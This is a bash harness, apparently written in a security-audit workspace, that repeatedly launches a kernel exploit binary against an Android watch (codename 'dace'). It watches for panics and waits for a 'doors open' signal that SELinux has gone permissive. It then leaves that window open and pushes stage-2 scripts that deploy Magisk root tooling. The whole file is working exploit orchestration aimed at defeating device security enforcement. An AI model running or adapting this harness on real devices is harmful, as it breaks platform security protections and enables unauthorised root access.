#!/bin/bash
# hunt.sh -- repeat shell-domain ignitions until one completes, then STOP and
# leave the session window OPEN for the caller.
#
#   work/hunt.sh [max_attempts] [KEY=VAL ...]
#
# Why this exists: the exploit is probabilistic (same binary, same recipe --
# one run completes, the next panics inside W1).  The upstream gate therefore
# asks for a RATE over repeated runs on one build, not a single shot.  This
# loop also serves as the catcher: it stops the moment `doors open` appears so
# the permissive window can be used before anything restores enforcing.
#
# Safety: device assertion, per-attempt health gate, /data only, never a
# partition, never persist.  A panic only reboots the watch (measured: comes
# back with enforce=1 and Bluetooth intact).
set -o pipefail
export MSYS_NO_PATHCONV=1
ROOT="E:/Users/Documents/Agent Workspace/security-audit/work"
N="${1:-6}"; shift || true
OVERRIDES="$*"
BIN="${BIN:-gl208}"
POLL_MAX="${POLL_MAX:-200}"

SERIAL="${ANDROID_SERIAL:-}"
[ -n "$SERIAL" ] || SERIAL="$(adb devices -l 2>/dev/null | awk '/ device /{print $1}' | head -1)"
[ -n "$SERIAL" ] || { echo "REFUSING: no adb device" >&2; exit 5; }
export ANDROID_SERIAL="$SERIAL"
[ "$(timeout 20 adb shell getprop ro.product.device 2>/dev/null | tr -d '\r')" = "dace" ] \
  || { echo "REFUSING: not dace" >&2; exit 5; }
sh_() { timeout 90 adb shell "$1" 2>&1 | tr -d '\r'; }

# --- device-loss handling -------------------------------------------------
# A panic reboots the watch and adb drops off the bus.  The first version of
# this loop compared boot_ids blindly, so "device not found" looked like a
# boot_id CHANGE and three consecutive attempts were burned on a watch that was
# still booting.  Never treat an adb error as a measurement.
is_bootid() {
  echo "$1" | grep -qE '^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$'
}
wait_device() {           # wait until the watch is back AND the framework is up
  local t=0
  while [ "$t" -lt 240 ]; do
    if timeout 15 adb -s "$SERIAL" get-state >/dev/null 2>&1 \
       && [ "$(sh_ 'getprop sys.boot_completed' | tr -d '\r')" = "1" ]; then
      return 0
    fi
    sleep 5; t=$((t+5))
  done
  echo "   !! device did not come back within 240s" >&2
  return 1
}

# recipe: canonical + overrides
#
# The staging file MUST live under $ROOT, not /tmp.  This script sets
# MSYS_NO_PATHCONV=1 (needed so adb sees Windows-style paths), which also turns
# OFF Git Bash's translation of unix paths -- so `adb push /tmp/hunt.recipe`
# handed adb the literal string "/tmp/hunt.recipe", found nothing, and failed
# while `>/dev/null 2>&1` ate the error.  Every hunt up to 2026-10-05 20:2x
# therefore ran with whatever recipe.env was already on the device: no
# GHOSTLOCK_PAIRS, no GHOSTLOCK_KEEP_PERMISSIVE.  Same family as the two other
# silent-rollback traps in this project -- so the push is now VERIFIED.
RECIPE_HOST="$ROOT/.hunt.recipe"
cp "$ROOT/recipe/dace-5.15.144.env" "$RECIPE_HOST"
for kv in GHOSTLOCK_PAIRS=8 GHOSTLOCK_KEEP_PERMISSIVE=1 $OVERRIDES; do
  k="${kv%%=*}"
  if grep -qE "^${k}=" "$RECIPE_HOST"; then sed -i "s|^${k}=.*|${kv}|" "$RECIPE_HOST"
  else printf '%s\n' "$kv" >> "$RECIPE_HOST"; fi
done
echo "recipe(host): $(grep -E '^(GHOSTLOCK_PAIRS|GHOSTLOCK_KEEP_PERMISSIVE|GHOSTLOCK_TASK_LEAK|GHOSTLOCK_MCAST_ATTEMPTS|GHOSTLOCK_W2_SECOND)=' "$RECIPE_HOST" | tr '\n' ' ')"
sh_ 'rm -f /data/local/tmp/recipe.env' >/dev/null
if ! adb push "$RECIPE_HOST" /data/local/tmp/recipe.env 2>&1 | grep -q "1 file pushed"; then
  echo "REFUSING: recipe push failed" >&2; exit 6
fi
n_host=$(wc -l < "$RECIPE_HOST" | tr -d ' ')
n_dev=$(sh_ 'wc -l < /data/local/tmp/recipe.env' | tr -d ' \r')
if [ "$n_host" != "$n_dev" ]; then
  echo "REFUSING: recipe did not land intact (host=$n_host lines, device=$n_dev)" >&2; exit 6
fi
for kv in GHOSTLOCK_PAIRS=8 GHOSTLOCK_KEEP_PERMISSIVE=1 $OVERRIDES; do
  if ! sh_ "grep -q '^${kv%%=*}=' /data/local/tmp/recipe.env && echo Y" | grep -q Y; then
    echo "REFUSING: $kv missing on the device copy of recipe.env" >&2; exit 6
  fi
done
echo "recipe(device): $(sh_ 'grep -E "^GHOSTLOCK_" /data/local/tmp/recipe.env | grep -v "^#" | tr "\n" " "' )"
adb push "$ROOT/dev-run208.sh" /data/local/tmp/run.sh >/dev/null 2>&1
# stage-2 orchestrator + the deployment tool it drives.  Pushed every hunt so
# neither can go stale (glstage.sh delegates to magisk_from_app.sh -- the
# files/sepolicy/daemon/stages/zygote ladder already exists; do not fork it).
adb push "$ROOT/glstage.sh" /data/local/tmp/glstage.sh >/dev/null 2>&1
adb push "$ROOT/tools/magisk_from_app.sh" /data/local/tmp/magisk_from_app.sh >/dev/null 2>&1
# NOTE: the manager APK is deliberately NOT pushed here and NOT installed here.
# Its /data/app directory does not survive the panic reboots the hunt needs, but
# a HIT does not panic -- so the manager is installed on the hit, by the host, in
# work/magisk-up.sh, together with magiskd.  Installing "before every attempt"
# would make the scheme depend on the corruption instead of avoiding it.
adb shell 'chmod 755 /data/local/tmp/run.sh /data/local/tmp/glstage.sh /data/local/tmp/magisk_from_app.sh; rm -f /data/local/tmp/glstage.log /data/local/tmp/magisk-deploy.log /data/local/tmp/glstage.status; sync' >/dev/null 2>&1

SUM="$ROOT/hunt-results.txt"; echo "=== hunt $(date) bin=$BIN n=$N ===" >> "$SUM"
ok=0
for i in $(seq 1 "$N"); do
  wait_device || break
  # .glstage_done is the run-once-per-boot guard inside glstage.sh: clear it here
  # so every attempt gets its own window, and clear the evidence files with it.
  sh_ 'rm -f /data/local/tmp/gl.out /data/local/tmp/.glstage_done /data/local/tmp/glstage.log /data/local/tmp/magisk-deploy.log /data/local/tmp/magiskd.*.out /data/local/tmp/d.*.out /data/local/tmp/glstage.daemon.rc /data/local/tmp/logcat-magisk.txt /data/local/tmp/glstage.status; rmdir /data/local/tmp/.glstage_lock 2>/dev/null; true' >/dev/null
  # Keep the package watcher alive across the panics the hunt needs (a reboot
  # kills it).  Append-only, so the last sample before a reboot and the first
  # after it bracket the disappearance -- which is how we tell an f2fs
  # checkpoint rollback (panic in between) from a cause that is ours (no panic).
  sh_ 'pgrep -f pkg-watch.sh >/dev/null 2>&1 || { nohup sh /data/local/tmp/pkg-watch.sh >/dev/null 2>&1 & }; echo W' >/dev/null
  bi0="$(sh_ 'cat /proc/sys/kernel/random/boot_id' | head -1)"
  bt0="$(sh_ 'dumpsys bluetooth_manager 2>/dev/null | grep -o "Bluetooth crashed [0-9]* times"')"
  # BFU/AFU: after every panic reboot the watch sits at the lock screen, and BFU
  # can make magiskd unable to read the manager APK.  Record it, or the result is
  # not comparable with anything else.  See work/unlock-state.sh.
  ce0="$(sh_ 'getprop sys.user.0.ce_available')"
  us0="$(sh_ 'dumpsys user 2>/dev/null | sed -n "s/.*State: \(RUNNING_[A-Z]*\).*/\1/p" | head -1')"
  echo "-- attempt $i/$N (boot $bi0, $bt0, ce_available=$ce0, user=$us0)"
  sh_ "cd /data/local/tmp && setsid ./run.sh $BIN >/dev/null 2>&1 & sleep 2; ps -A -o NAME | grep -c $BIN" >/dev/null
  res="timeout"; t=0
  while [ "$t" -lt "$POLL_MAX" ]; do
    sleep 10; t=$((t+10))
    bi="$(sh_ 'cat /proc/sys/kernel/random/boot_id' | head -1)"
    if ! is_bootid "$bi"; then
      # An unreadable boot_id is NOT a panic.  Measured 2026-10-06 16:0x: the
      # first poll after launch landed while the payload's spray was loading the
      # device, adb hiccuped, and the run was reported "PANIC ((adb lost))" at
      # t=10s -- while pstore showed the real panic at uptime 231 s.  The loop
      # then broke out immediately, so a late `doors open` could never be seen.
      # Same class of error as the old "adb error == bootid change" bug.  Retry
      # before believing it, and prefer the honest "adb unreadable" verdict.
      sleep 5
      bi="$(sh_ 'cat /proc/sys/kernel/random/boot_id' | head -1)"
      if ! is_bootid "$bi"; then
        if sh_ 'getprop sys.boot_completed' | grep -q '^1$'; then
          # the device answers /proc and is still up -> adb glitch, keep watching
          echo "   [t=${t}s] boot_id unreadable but the device is up -- ignoring (adb glitch)"
          continue
        fi
        pc="(adb lost)"; wait_device; res="PANIC ($pc)"; break
      fi
    fi
    if [ "$bi" != "$bi0" ]; then
      pc="$(sh_ 'cat /sys/fs/pstore/dmesg-ramoops-0 2>/dev/null | grep -m1 "pc : " | sed "s/.*pc : //"')"
      res="PANIC ($pc)"; break
    fi
    if sh_ 'grep -q "doors open" /data/local/tmp/gl.out 2>/dev/null && echo Y' | grep -q Y; then
      res="SUCCESS"; ok=1; break
    fi
    alive="$(sh_ "ps -A -o NAME | grep -c '^$BIN\$'")"
    if [ "$alive" = "0" ]; then res="died"; break; fi
  done
  en="$(sh_ 'getenforce')"
  echo "   -> $res (t=${t}s, selinux=$en)"
  echo "attempt $i: $res t=${t}s selinux=$en ce=$ce0 user=$us0" >> "$SUM"

  # ---- evidence fidelity (added 2026-10-06) --------------------------------
  # Two traps cost real conclusions today:
  #  1. `gl.out` is deleted at launch, so reading it while the harness is still
  #     in an earlier phase returns the PREVIOUS run's content -- I once
  #     concluded "the override did not take" from a stale file whose banner was
  #     an hour old.  Always fingerprint it (banner/time/boot_id) before reading.
  #  2. A panic kills the block-buffered stdout, so `gl.out` can be empty even
  #     though the run happened; the payload's own direct-write log and pstore
  #     are the reliable channels.
  # So: archive both per attempt, plus the Oops.
  mkdir -p "$ROOT/hunt-evidence"
  adb shell "cat /data/local/tmp/gl.out" > "$ROOT/hunt-evidence/a$i.gl.out" 2>/dev/null
  adb shell 'cat /sys/fs/pstore/dmesg-ramoops-0' > "$ROOT/hunt-evidence/a$i.ramoops.txt" 2>/dev/null
  echo "[evidence] a$i: gl.out=$(wc -c < "$ROOT/hunt-evidence/a$i.gl.out" 2>/dev/null)B banner=[$(grep -ah '=== launch' "$ROOT/hunt-evidence/a$i.gl.out" 2>/dev/null | tail -1 | cut -c1-60)]"
  if [ "$ok" = "1" ]; then
    echo "== SUCCESS on attempt $i -- window left OPEN, stopping =="
    sh_ 'grep -E "doors open|shell up|write LANDED|uid =|enforce=" /data/local/tmp/gl.out | tail -12'
    echo "-- stage-2 log --"
    sh_ 'cat /data/local/tmp/glstage.log 2>/dev/null | tail -40'
    break
  fi
  # wait for the reboot to settle before the next attempt
  wait_device || true
  sleep 10
done
echo "== outcomes: $ok / $i ==" | tee -a "$SUM"
